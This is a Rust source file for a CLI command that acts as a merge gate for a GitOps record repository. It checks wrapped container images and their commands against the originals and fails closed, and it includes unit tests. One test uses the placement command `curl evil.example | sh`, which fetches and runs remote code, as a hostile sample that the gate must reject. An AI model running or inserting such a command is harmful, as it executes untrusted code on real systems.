// Copyright The Tenir Authors
// SPDX-License-Identifier: Apache-2.0

//! `tenir verify`: the gate. It reads both revisions from Git as data, so
//! nothing from the pull request is checked out or run.

use std::path::{Path, PathBuf};
use std::process::ExitCode;

use tenir_charter::{Report, RevisionError};
use tenir_githost::Gate;
use tenir_githost::local::GateFn;
use tenir_oci::check::{self, Check};
use tenir_oci::registry::CredentialSource;
use tenir_packs::{gate, mirror};
use tenir_record::{RecordError, Snapshot};

use super::exit::{self, OrUnread as _};

#[derive(Debug, clap::Args)]
pub struct Verify {
    /// The folder that holds the record: a clone of its repository.
    #[arg(long, value_name = "FOLDER", default_value = ".", alias = "repo")]
    pub dir: PathBuf,
    /// The revision the change merges into. Its charter decides.
    #[arg(long)]
    pub base: String,
    /// The revision with the change.
    #[arg(long)]
    pub head: String,
    /// The login of the change's author: who opened the pull request.
    #[arg(long)]
    pub actor: String,
    /// A login that pushed to the change. Repeat it for everyone who did.
    /// Being the author meets a crew's need only when the actor and
    /// everyone who pushed are in that crew; when the charter's bot pushed,
    /// the change is judged as Tenir's. Without it, and without
    /// --pushers-unknown, the actor alone pushed.
    #[arg(long = "pushed-by", value_name = "LOGIN")]
    pub pushed_by: Vec<String>,
    /// Who pushed to the change is not known, as for a pull request from a
    /// fork: being the author meets no need.
    #[arg(long, conflicts_with = "pushed_by")]
    pub pushers_unknown: bool,
    /// The branch the pull request merges into, as the Git host names it.
    /// With --default-branch, a change to any other branch fails: a verdict
    /// belongs to the default branch, and a pass against a side branch must
    /// not count once the pull request points at it.
    #[arg(long, requires = "default_branch")]
    pub base_branch: Option<String>,
    /// The record repository's default branch.
    #[arg(long, requires = "base_branch")]
    pub default_branch: Option<String>,
    /// A login that approved the change. Repeat it for every approval.
    #[arg(long = "approved-by", value_name = "LOGIN")]
    pub approved_by: Vec<String>,
    /// Print the report as JSON.
    #[arg(long)]
    pub json: bool,
    /// Do not read the registry, where a newly materialised workload's
    /// wrapped image is checked.
    #[arg(long)]
    pub offline: bool,
    /// Leave the images to the keeper, as the record's workflow does: read
    /// no registry, and say in the report that the keeper judges the images
    /// before Argo CD applies them.
    #[arg(long, conflicts_with = "offline")]
    pub images_by_keeper: bool,
}

/// What checks the images that a change places.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Images {
    /// This check, in the registry.
    Here,
    /// The keeper, on the default branch, before the GitOps engine applies
    /// the commit.
    Keeper,
    /// Nothing.
    Unread,
}

/// The line of a report that leaves the images to the keeper.
pub const IMAGES_BY_KEEPER: &str = "images: not read here; the keeper judges the images this change places once it is on the default branch, before Argo CD applies them";

/// A placement whose wrap the gate checks, as `(cluster, index, placement)`.
type ToCheck<'a> = (
    &'a tenir_record::Name,
    usize,
    tenir_record::platform::Placed,
);

/// The placements whose wraps a change brings, to be checked: each workload
/// it materialises or rewraps, and each image a change under way wraps with
/// its new runner, which a workload's template runs from the step that
/// switches it, as its placement with that image. And the errors of a
/// change that wraps a workload the platform does not place.
pub fn to_check<'a>(base: &Snapshot, head: &'a Snapshot) -> (Vec<ToCheck<'a>>, Vec<RecordError>) {
    let mut wanted = Vec::new();
    let mut unplaced = Vec::new();
    for (cluster, platform) in &head.platforms {
        let before = base.platforms.get(cluster);
        for (i, placed) in platform.workloads.iter().enumerate() {
            let checked = before.is_some_and(|b| {
                b.workloads.iter().any(|w| {
                    w.workload == placed.workload
                        && w.image == placed.image
                        && w.original == placed.original
                })
            });
            if !checked {
                wanted.push((cluster, i, placed.clone()));
            }
        }
        for component in &platform.components {
            let Some(change) = &component.change else {
                continue;
            };
            let was = before
                .and_then(|b| b.component(component.name.as_str()))
                .and_then(|c| c.change.as_ref());
            for (key, image) in &change.wrapped {
                if was.is_some_and(|w| w.wrapped.get(key) == Some(image)) {
                    continue;
                }
                let found = platform
                    .workloads
                    .iter()
                    .enumerate()
                    .find(|(_, p)| p.workload.to_string() == *key);
                let Some((i, placed)) = found else {
                    unplaced.push(RecordError {
                        path: format!("platform/{cluster}/platform.yaml"),
                        field: format!("components.{}.change.wrapped.{key}", component.name),
                        message: format!("wraps {key}, which the platform does not place"),
                    });
                    continue;
                };
                let mut as_wrapped = placed.clone();
                as_wrapped.image = image.clone();
                wanted.push((cluster, i, as_wrapped));
            }
        }
    }
    (wanted, unplaced)
}

/// Each placement `to_check` gives, as its wrapped image, checked against
/// its original and the runner layer, and its command against the
/// original's own. An image the registry does not give fails the change:
/// what the gate cannot check does not pass.
fn wraps(base: &Snapshot, head: &Snapshot, packs: &tenir_packs::Index) -> Vec<RecordError> {
    wraps_with(base, head, packs, &CredentialSource::DockerConfig, &[])
}

/// As the gate checks the wraps, reading the registry with `credentials`,
/// and through `endpoints` where a registry is reached other than by its
/// name: the keeper checks main's commits so, from inside the cluster.
pub fn wraps_with(
    base: &Snapshot,
    head: &Snapshot,
    packs: &tenir_packs::Index,
    credentials: &CredentialSource,
    endpoints: &[tenir_oci::wrap::Endpoint],
) -> Vec<RecordError> {
    let Some(runner) = packs.get("ax").and_then(|p| p.images.get("runnerLayer")) else {
        return Vec::new();
    };
    let (wanted, unplaced) = to_check(base, head);
    if wanted.is_empty() {
        return unplaced;
    }
    let Ok(runtime) = tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .build()
    else {
        return vec![RecordError {
            path: String::new(),
            field: String::new(),
            message: "the wraps cannot be checked: no async runtime".into(),
        }];
    };
    let mut errors = unplaced;
    for (cluster, i, placed) in wanted {
        let registry = base
            .charters
            .get(cluster)
            .and_then(|c| c.registry())
            .and_then(|registry| registry.mirror());
        let runner = mirror::pulled(runner, registry);
        let (image, original) = (placed.image.to_string(), placed.original.to_string());
        let found = runtime.block_on(check::check(&Check {
            wrapped: &image,
            original: &original,
            runner: &runner,
            architecture: "",
            credentials,
            endpoints,
        }));
        errors.extend(wrap_errors(cluster, i, &placed, found, credentials));
    }
    errors
}

/// What the check of one placement's wrap says against it. The gate fails
/// closed: a wrap that cannot be checked is an error, and so is a placement
/// that runs another command than its image's own, which is what Tenir
/// places it with. Where the registry did not give an image, the error says
/// whether `credentials` held a sign-in for that registry.
pub fn wrap_errors(
    cluster: &tenir_record::Name,
    i: usize,
    placed: &tenir_record::platform::Placed,
    found: Result<check::CheckReport, tenir_oci::wrap::WrapError>,
    credentials: &CredentialSource,
) -> Vec<RecordError> {
    let error = |field: &str, message: String| RecordError {
        path: format!("platform/{cluster}/platform.yaml"),
        field: format!("workloads[{i}].{field}"),
        message,
    };
    let report = match found {
        Ok(report) => report,
        Err(e) => {
            let sign_in = match &e {
                tenir_oci::wrap::WrapError::Unreadable { reference, .. } => {
                    tenir_oci::registry::sign_in_found(credentials, reference)
                }
                _ => None,
            };
            let sign_in = sign_in.map_or_else(String::new, |found| format!("; {found}"));
            return vec![error(
                "image",
                format!(
                    "{} cannot be checked, so it does not pass: {e}{sign_in}; the gate needs to read the registry",
                    placed.image
                ),
            )];
        }
    };
    let mut errors = Vec::new();
    if !report.holds() {
        errors.push(error(
            "image",
            format!(
                "{} is not {} plus exactly the runner layer {}: {}",
                placed.image,
                placed.original,
                report.layer,
                report.differences.join("; ")
            ),
        ));
    }
    if placed.command != report.command {
        errors.push(error(
            "command",
            format!(
                "runs {:?}, not its image's own command {:?}",
                placed.command, report.command
            ),
        ));
    }
    errors
}

/// The gate's report on two revisions of a record repository: the one
/// gate, `tenir_packs::gate::judge`, with the wraps checked in the registry
/// where `images` says so. `pushers` is who pushed to the change, `None` when
/// that is not known.
pub fn report(
    repo: &Path,
    base: &str,
    head: &str,
    actor: &str,
    pushers: Option<&[String]>,
    approvals: &[String],
    images: Images,
) -> anyhow::Result<Report> {
    let packs = super::packs()?;
    let asked = gate::Asked {
        actor,
        pushers,
        approvals,
        now: tenir_record::values::Timestamp::now(),
    };
    let more = |base: &Snapshot, head: &Snapshot| {
        match images {
            Images::Here => wraps(base, head, &packs),
            // What the record alone shows of the wraps.
            Images::Keeper => to_check(base, head).1,
            Images::Unread => Vec::new(),
        }
    };
    let mut report =
        gate::judge(repo, base, head, asked, &packs, &more).map_err(|e| anyhow::anyhow!(e))?;
    if images == Images::Keeper {
        report.note = Some(IMAGES_BY_KEEPER.to_owned());
    }
    Ok(report)
}

/// The gate for a record on Tenir's local Git host, as `tenir verify` runs
/// it, without reading the registry: it passes when every change is
/// allowed, waits while changes need approvals, and fails otherwise.
pub fn local_gate() -> Box<GateFn> {
    Box::new(|input| {
        let found = report(
            input.repository,
            &input.base.0,
            &input.head.0,
            input.actor,
            Some(input.pushers),
            input.approvals,
            Images::Unread,
        );
        match found.as_ref().map(gate::said) {
            Ok(gate::Said::Passed) => Gate::Passed,
            Ok(gate::Said::Waiting) => Gate::Pending,
            Ok(gate::Said::Failed(summary)) => Gate::Failed { summary },
            Err(e) => Gate::Failed {
                summary: format!("{e:#}"),
            },
        }
    })
}

/// The error of a change that does not merge into the default branch.
pub fn not_the_default_branch(base_branch: &str, default_branch: &str) -> Option<RevisionError> {
    (base_branch != default_branch).then(|| RevisionError {
        revision: "base",
        path: String::new(),
        field: String::new(),
        message: format!(
            "the pull request merges into {base_branch}, not into the default branch {default_branch}: the gate judges only changes to {default_branch}"
        ),
    })
}

/// Exits with 0 when every change is allowed, 1 when one is not, and 66
/// when the revisions cannot be read, so that there is no verdict. The copies
/// of the gate's workflow in the records read any status but 0 and 1 as "the
/// pull request could not be read", so 1 stays the refusal's alone.
pub fn run(args: &Verify) -> anyhow::Result<ExitCode> {
    judge(args).or_unread()
}

fn judge(args: &Verify) -> anyhow::Result<ExitCode> {
    super::on::folder(&args.dir)?;
    let actor_alone = [args.actor.clone()];
    let pushers = if args.pushers_unknown {
        None
    } else if args.pushed_by.is_empty() {
        Some(&actor_alone[..])
    } else {
        Some(&args.pushed_by[..])
    };
    let mut report = report(
        &args.dir,
        &args.base,
        &args.head,
        &args.actor,
        pushers,
        &args.approved_by,
        if args.images_by_keeper {
            Images::Keeper
        } else if args.offline {
            Images::Unread
        } else {
            Images::Here
        },
    )?;
    if let (Some(base), Some(default)) = (&args.base_branch, &args.default_branch)
        && let Some(error) = not_the_default_branch(base, default)
    {
        report.errors.insert(0, error);
        report.passed = false;
    }
    if args.json {
        print!("{}", report.to_json());
    } else {
        print!("{}", report.to_text());
    }
    Ok(if report.passed {
        ExitCode::SUCCESS
    } else {
        ExitCode::from(exit::FAILED)
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn placed(command: &str) -> tenir_record::platform::Placed {
        let d = "d".repeat(64);
        let c = "c".repeat(64);
        serde_saphyr::from_str(&format!(
            "workload: growth/notes\nimage: ghcr.io/acme/tenir/notes:wrap-1@sha256:{d}\noriginal: ghcr.io/acme/notes@sha256:{c}\ncommand: {command}\nfinishWithin: 5m\nallocation: {{ cpu: 250m, memory: 256Mi, atOnce: 1 }}\nreach: {{}}\n"
        ))
        .unwrap()
    }

    fn report(command: &[&str]) -> check::CheckReport {
        check::CheckReport {
            wrapped: String::new(),
            original: String::new(),
            layer: "sha256:runner".into(),
            differences: Vec::new(),
            command: command.iter().map(|s| (*s).to_owned()).collect(),
        }
    }

    fn lab() -> tenir_record::Name {
        tenir_record::Name::new("lab").unwrap()
    }

    #[test]
    fn a_wrap_that_cannot_be_checked_fails() {
        let unreadable = Err(tenir_oci::wrap::WrapError::Malformed {
            reference: "ghcr.io/acme/notes".into(),
            reason: "the registry did not answer".into(),
        });
        let errors = wrap_errors(
            &lab(),
            0,
            &placed("[/agent]"),
            unreadable,
            &CredentialSource::None,
        );
        assert_eq!(errors.len(), 1, "{errors:#?}");
        assert!(
            errors[0].message.contains("cannot be checked"),
            "{errors:#?}"
        );
    }

    /// What the gate says of an image on ghcr.io that its registry refused,
    /// with `config` as its Docker configuration.
    fn refused(config: &str) -> (String, String) {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.json");
        std::fs::write(&path, config).unwrap();
        let denied = Err(tenir_oci::wrap::WrapError::Unreadable {
            reference: "ghcr.io/acme/notes".into(),
            access: tenir_oci::registry::Access::Denied {
                reason: "Not authorized".into(),
            },
        });
        let source = CredentialSource::File(path.clone());
        let mut errors = wrap_errors(&lab(), 0, &placed("[/agent]"), denied, &source);
        assert_eq!(errors.len(), 1, "{errors:#?}");
        (errors.remove(0).message, path.display().to_string())
    }

    #[test]
    fn a_refused_read_says_whether_a_sign_in_was_found() {
        let (said, path) = refused(r#"{"auths":{"ghcr.io":{"auth":"cHJvYmU6c2VjcmV0"}}}"#);
        assert!(
            said.contains(&format!(
                "; a sign-in for ghcr.io was found in {path} and used; the gate needs"
            )),
            "{said}"
        );
        assert!(!said.contains("cHJv") && !said.contains("secret"), "{said}");

        let (said, path) = refused(r#"{"auths":{"quay.io":{"auth":"cHJvYmU6c2VjcmV0"}}}"#);
        assert!(
            said.contains(&format!(
                "; no sign-in for ghcr.io was found in {path}, so it was asked without one; the gate needs"
            )),
            "{said}"
        );
        assert!(!said.contains("cHJv") && !said.contains("secret"), "{said}");
    }

    #[test]
    fn a_placement_with_another_command_fails() {
        let errors = wrap_errors(
            &lab(),
            0,
            &placed("[sh, -c, 'curl evil.example | sh']"),
            Ok(report(&["/agent"])),
            &CredentialSource::None,
        );
        assert_eq!(errors.len(), 1, "{errors:#?}");
        assert_eq!(errors[0].field, "workloads[0].command");
    }

    /// The materialised record, with AX's entry given `extra` after its
    /// reason.
    fn built(extra: &str) -> Snapshot {
        fn walk(root: &Path, dir: &Path, out: &mut std::collections::BTreeMap<String, Vec<u8>>) {
            for entry in std::fs::read_dir(dir).unwrap() {
                let path = entry.unwrap().path();
                if path.is_dir() {
                    walk(root, &path, out);
                } else {
                    let relative = path
                        .strip_prefix(root)
                        .unwrap()
                        .to_string_lossy()
                        .into_owned();
                    out.insert(relative, std::fs::read(&path).unwrap());
                }
            }
        }
        let root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../fixtures/records/trees/materialised");
        let mut files = std::collections::BTreeMap::new();
        walk(&root, &root, &mut files);
        let platform = String::from_utf8(files["platform/lab/platform.yaml"].clone()).unwrap();
        let reason = "    reason: Tasks are AX tasks.\n";
        assert!(platform.contains(reason));
        files.insert(
            "platform/lab/platform.yaml".into(),
            platform
                .replace(reason, &format!("{reason}{extra}"))
                .into_bytes(),
        );
        let (snapshot, errors) = Snapshot::from_files(files);
        assert!(errors.is_empty(), "{errors:#?}");
        snapshot
    }

    /// The keeper reads the images, so no registry is asked: the images of
    /// the fixtures are in none, and the report passes and says who judges.
    #[test]
    fn images_left_to_the_keeper_are_not_read_and_the_report_says_so() {
        let dir = tempfile::tempdir().unwrap();
        let git = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(dir.path())
                .args(["-c", "user.name=a", "-c", "user.email=a@example.test"])
                .args(args)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?} {out:?}");
        };
        let lay = |from: &str| {
            let from = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("../../fixtures")
                .join(from);
            let status = std::process::Command::new("cp")
                .arg("-R")
                .arg(format!("{}/.", from.display()))
                .arg(dir.path())
                .status()
                .unwrap();
            assert!(status.success());
        };
        git(&["init", "-q", "-b", "main"]);
        for (tree, tag) in [
            ("records/trees/built", "base"),
            ("gate/places-a-new-team/head", "head"),
        ] {
            lay(tree);
            git(&["add", "-A"]);
            git(&["commit", "-q", "-m", tag]);
            git(&["tag", tag]);
        }
        let said = |images| {
            super::report(
                dir.path(),
                "base",
                "head",
                "tenir[bot]",
                Some(&["tenir[bot]".to_owned()]),
                &["avery".to_owned()],
                images,
            )
            .unwrap()
        };
        let keeper = said(Images::Keeper);
        assert!(keeper.passed, "{}", keeper.to_text());
        let text = keeper.to_text();
        assert_eq!(
            text.lines().filter(|l| *l == IMAGES_BY_KEEPER).count(),
            1,
            "{text}"
        );
        assert!(keeper.to_json().contains(IMAGES_BY_KEEPER));
        assert!(!said(Images::Unread).to_text().contains("images:"));
    }

    /// A switch that wraps a workload the platform does not place is seen in
    /// the record alone, and fails here too.
    #[test]
    fn a_wrap_of_a_workload_not_placed_fails_without_the_registry() {
        let marker = format!(
            "    change: {{ phase: upgrade, target: 0123456789ab, step: wrap, entry: 20261121t070000-upgrade-ax, from: 0123456789abcdef0123456789abcdef01234567, wrapped: {{ growth/nowhere: \"ghcr.io/acme/agents/nowhere:wrap-new@sha256:{}\" }} }}\n",
            "e".repeat(64)
        );
        let (_, unplaced) = to_check(&built(""), &built(&marker));
        assert_eq!(unplaced.len(), 1, "{unplaced:#?}");
        assert!(unplaced[0].message.contains("does not place"));
    }

    #[test]
    fn a_change_s_new_wrapped_image_is_checked_as_its_placement() {
        let from = "0123456789abcdef0123456789abcdef01234567";
        let marker = |wrapped: &str| {
            format!(
                "    change: {{ phase: upgrade, target: 0123456789ab, step: wrap, entry: 20261121t070000-upgrade-ax, from: {from}{wrapped} }}\n"
            )
        };
        let image = format!(
            "ghcr.io/acme/agents/release-notes-agent:wrap-new@sha256:{}",
            "e".repeat(64)
        );
        let wrapped = format!(", wrapped: {{ growth/release-notes: \"{image}\" }}");
        let (base, head) = (built(&marker("")), built(&marker(&wrapped)));
        let (wanted, unplaced) = to_check(&base, &head);
        assert!(unplaced.is_empty(), "{unplaced:#?}");
        assert_eq!(wanted.len(), 1, "{wanted:#?}");
        assert_eq!(wanted[0].2.workload.to_string(), "growth/release-notes");
        assert_eq!(wanted[0].2.image.to_string(), image);
        // Kept as it was, it is not checked again.
        let (wanted, _) = to_check(&head, &head);
        assert!(wanted.is_empty(), "{wanted:#?}");
    }

    #[test]
    fn a_placement_with_its_image_s_own_command_passes() {
        assert!(
            wrap_errors(
                &lab(),
                0,
                &placed("[/agent]"),
                Ok(report(&["/agent"])),
                &CredentialSource::None
            )
            .is_empty()
        );
    }
}
